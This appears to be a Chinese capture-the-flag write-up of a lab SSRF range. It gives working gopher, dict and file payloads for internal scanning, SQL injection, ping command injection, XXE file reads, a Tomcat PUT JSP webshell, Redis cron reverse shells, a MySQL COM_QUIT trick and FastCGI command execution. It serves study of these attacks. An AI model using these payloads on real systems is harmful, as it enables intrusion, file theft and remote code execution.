---
title: SSRF 靶场（阶段三）
categories:
  - 2026极客
  - Web
tags:
  - SSRF
  - gopher
  - 内网渗透
  - 靶场
description: web 靶场
abbrlink: 7fd6155e
date: 2027-01-02 17:50:00
---

<!-- more -->

- 综合靶场：入口 1 个 + 9 个靶机（含本机）
- 入口页给出拓扑：`172.72.23.22:CodeExec`、`23:SQLi`、`24:CommandExec`、`25:XXE`、`26:Tomcat`、`27:RedisUnauth`、`28:RedisAuth`、`29:MySQL`，并提示用 file 协议查看 hosts

## 1. 入口探测

### 读 hosts 拿本机 IP

- 输入 `file:///etc/hosts`，回显里本机是 `172.72.23.21`，其余是回环与 IPv6 记录

![file 读 hosts](01-entry-hosts.png)

### ARP 表找相邻主机

- 输入 `file:///proc/net/arp`，看到相邻的存活主机：`172.72.23.22` 到 `29`

![ARP 表](02-arp-table.png)

### Burp 爆破 HTTP 服务

- 拦截入口页请求，参数为 `url=http%3A%2F%2F172.72.23.§23§`，把 IP 最后一段设为 payload 位
- Attack type 选 Sniper，数字范围 1–30，步长 1

![Intruder Sniper 与 payload 位置](03-intruder-position.png)

![payload 数字范围设置](04-intruder-range.png)

- 结果里 22、23、24、25 开通了 HTTP 服务；28 开的是 Redis，返回的是特殊报错信息，长度也异常
- 有拓扑后不再用 dict 协议的 Cluster bomb 爆破开放端口，直接把题目给的服务作为已知信息（防止把容器打崩）

![Intruder 结果](05-intruder-result.png)

## 2. 现成 webshell 与 SQL 注入

### web2 现成木马

- `http://172.72.23.22/shell.php` 直接有作者留的 shell 木马，先试权限：`?cmd=id`
- 回显 `uid=82(www-data) gid=82(www-data) groups=82(www-data)`

![web2 执行 id](06-web2-id.png)

- `ls /` 看根目录，根目录下有 flag

![web2 ls /](07-web2-ls-root.png)

- `cat /flag`

![web2 cat /flag](08-web2-flag.png)

`helloctf{you_got_flag_22}`

### web3 联合注入

- 测闭合：`id=1` 的回显与 `id=2-1` 一样，说明是纯数字闭合
- `order by 3` 正常，`order by 4` 报 `Unknown column '4' in 'order clause'`，一共三列

![web3 order by 探测](09-web3-order-by.png)

- 联合注入找回显位：`id=1 union select 1,2,3-- -`，回显位是 2、3

![web3 union 找回显位](10-web3-union.png)

- 依次爆库名、表名：`id=1 union select (select database()),(select group_concat(table_name) from information_schema.ta...`，得到库 `ctf`，表 `flag,users`

![web3 查库名表名](11-web3-tables.png)

- 查列名：`... group_concat(column_name) from information_schema.columns ...`，得到列 `id,data`，flag 在 `data` 里

![web3 查列名与 flag](12-web3-flag.png)

`helloctf{you_got_flag_23}`

## 3. 命令执行与 XML 外部实体

### web4 ping 命令注入

- 看页面源码：`<input type="text" class="form-control" name="target" placeholder="输入IP地址或域名" pattern="^[a-zA-Z0-9.-]+$" title="请输入有效的IP地址或域名">`
- 说明传参是 `target`，前端校验只允许字母、数字、点、横线

![web4 页面源码](13-web4-input-source.png)

- 抓包 `gopher://172.72.23.24:80/_` 的初版请求放进 Repeater 修改：`target=127.0.0.1;cat /flag`

```http
POST /ping.php HTTP/1.1
Host: 172.72.23.24
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

target=127.0.0.1;cat /flag
```

![web4 原始请求](14-web4-ping-request.png)

- 把上面这段报文接到 `gopher://172.72.23.24:80/_` 后面，两次 URL 编码后发送

![web4 gopher 发送与响应](15-web4-gopher-repeater.png)

- 得到 flag

![web4 flag](16-web4-flag.png)

`helloctf{you_got_flag_24}`

### web5 XXE 读文件

- 没学过 XXE，比 LFI 多了一点知识点；只了解文件读取的逻辑：先赋值再调用
- 先看页面，有用的信息：
  - `url: window.location.href`：输入的信息是放进这个 URL 里去运行的，所以要 POST 的是这个 URL，而不是当前页面
  - `login()`：把输入拼成 XML 字符串 `var data`，以 `contentType: "application/xml; charset=utf-8"` 发出

![web5 前端 JS](17-web5-xml-js.png)

- payload：

```
gopher://172.72.23.25:80/_POST%20%2F%20HTTP%2F1.1%0D%0AHost%3A%20172.72.23.25%0D%0AContent-Type%3A%20application%2Fxml%3Bcharset%3Dutf-8%0D%0AContent-Length%3A%20165%0D%0AConnection%3A%20close%0D%0A%0D%0A%3C%3Fxml%20version%3D%221.0%22%20encoding%3D%22UTF-8%22%3F%3E%0D%0A%3C%21DOCTYPE%20user%20%5B%0D%0A%3C%21ENTITY%20xxe%20SYSTEM%20%22file%3A%2F%2F%2Fflag%22%3E%0D%0A%5D%3E%0D%0A%3Cuser%3E%3Cusername%3E%26xxe%3B%3C%2Fusername%3E%3Cpassword%3E123456%3C%2Fpassword%3E%3C%2Fuser%3E
```

- 回显里读出 flag

![web5 XXE 响应](18-web5-xxe-flag.png)

`helloctf{you_got_flag_25}`

## 4. Tomcat 与 Redis

### web6 Tomcat PUT 写马

- 没有特殊点，按部就班写一个木马进去
- payload：

```
gopher://172.72.23.26:8080/_PUT%20/shell.jsp/%20HTTP/1.1%0D%0AHost%3A%20172.72.23.26%3A8080%0D%0AContent-Type%3A%20text/plain%0D%0AContent-Length%3A%20201%0D%0A%0D%0A%3C%25%20java.io.InputStream%20in%20%3D%20Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%25%3E
```

- 响应 `HTTP/1.1 201`，写入成功

![web6 PUT 写入 shell.jsp](19-web6-tomcat-put.png)

- 访问 `http://172.72.23.26:8080/shell.jsp?cmd=cat%20/flag`

![web6 执行命令拿 flag](20-web6-flag.png)

`helloctf{you_got_flag_26}`

### web7 Redis 未授权计划任务

- 未授权计划任务反弹 shell
- 先用 dict 协议 `info` 看 Redis 版本信息（可省略，模拟一下更真实）：`dict://172.72.23.27:6379/info`，看到 `redis_version:5.0.5`、`port:6379`、`config_file:/etc/redis.conf`

![web7 dict info](21-web7-redis-info.png)

- dict 查当前保存目录：`dict://172.72.23.27:6379/config:get:dir`，返回 `/`

![web7 dict 查 dir](22-web7-redis-dir.png)

- Gopherus3 里没有反弹 shell 的模块，改用手工构造 gopher 写计划任务
- 关闭 Windows 防火墙：`Set-NetFirewallProfile -Profile Domain,Private,Public -Enabled False`

![关闭防火墙](23-firewall-off.png)

- 监听端口：`.\ncate.exe -lvnp 4444`

![ncat 监听 4444](24-ncat-listen-4444.png)

- 用 gopher 伪协议写入计划任务反弹 shell（flushall → 关压缩 → set 写入 crontab 文本 → 改 dir 与 dbfilename → save）

![web7 写计划任务 payload](25-web7-cron-payload.png)

- 监听终端收到回连，`cat /flag` 拿到 flag

![web7 监听终端拿到 flag](26-web7-flag.png)

`helloctf{you_got_flag_27}`

### web8 Redis 认证计划任务

- 先看页面：`http://172.72.23.28/`，结尾 `easy lfi`，是文件包含漏洞；当时还没学 LFI，临时了解后做的，没有绕过和过滤
- 页面代码是 `if(isset($_GET['file'])){ include($_GET['file']); }` 一类

![web8 页面与 LFI](27-web8-lfi-page.png)

- 先读 `/etc/redis.conf` 拿密码：`requirepass P@ssw0rd`

![web8 读 redis.conf](28-web8-redis-conf.png)

- 有密码后与 web7 无异，只是在命令序列开头加 `AUTH P@ssw0rd`
- 第一次尝试拿到的是 27 的 flag：27 里写的计划任务还在跑，抢了端口
- 删掉 27 的定时任务，改在 5555 端口监听，拿到本关 flag

![web8 监听 5555 拿 flag](29-web8-flag.png)

`flag{7b992efb5ab23a3a3d5100e366c48423}`

## 5. MySQL 与 FastCGI

### web9 MySQL 超时与 COM_QUIT

- 未授权查询，用 Gopherus 生成查询语句：`gopherus3 --exploit mysql`，查询 `select updatexml(1,concat(0x7e,database(),0x7e),1)`

![web9 gopherus 生成查询](30-web9-gopherus-query.png)

- 改 IP 后攻击，失败：返回中没有预想的库名
- 原因：Gopherus 在前面加了太多没必要的验证信息（握手、认证），而靶机 MySQL 是空密码；处理这一大段信息耗时过多，MySQL 返回数据总用时超过页面加载时限，被夹断

![web9 第一次返回](31-web9-timeout.png)

- 换思路：让它在超时前挂断，把数据带出来——强制断联包 `COM_QUIT`
  - 原理：TCP 连接里数据包序列号必须严格递增；登录包为 1、查询包为 0，识别到第三个序列号突变为 255 的包，触发协议错误，把 TCP 连接关闭，避开超时
- 按这个办法查库、查表、查字段名，把 flag 找出
- payload：

```
gopher://172.72.23.29:3306/_%26%00%00%01%05%a2%00%00%00%00%00%01%21%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00root%00%00D%00%00%00%03select%20concat%280x23232323%2c%20%28select%20flag%20from%20flag.test%29%2c%200x23232323%29%01%00%00%ff%01
```

- 响应里出现 `####helloctf{you_got_flag_29}####` 和 `Got packets out of order`

![web9 拿到 flag](32-web9-flag.png)

`helloctf{you_got_flag_29}`

### web10 FastCGI 命令执行

- 隐藏关，`172.72.23.30` 的 PHP-FPM，FastCGI 协议
- 用 Gopherus 构造 payload：`gopherus3 --exploit fastcgi`
  - 提示填服务器上确定存在的 `.php` 文件，默认 `/usr/local/lib/php/pearcmd.php`
  - terminal command 填 `id`

![web10 gopherus 生成 FastCGI payload](33-web10-gopherus-fastcgi.png)

- 发送后读出 `id`：`uid=33(www-data) gid=33(www-data)`，`X-Powered-By: PHP/8.5.12`

![web10 id 回显](34-web10-id.png)

- 本关没有 flag：提示说执行 `id` 命令获得回显就算成功，参考链接是 FastCGI 协议分析与 PHP-FPM 未授权访问的文章

![web10 关卡提示](35-web10-tip.png)
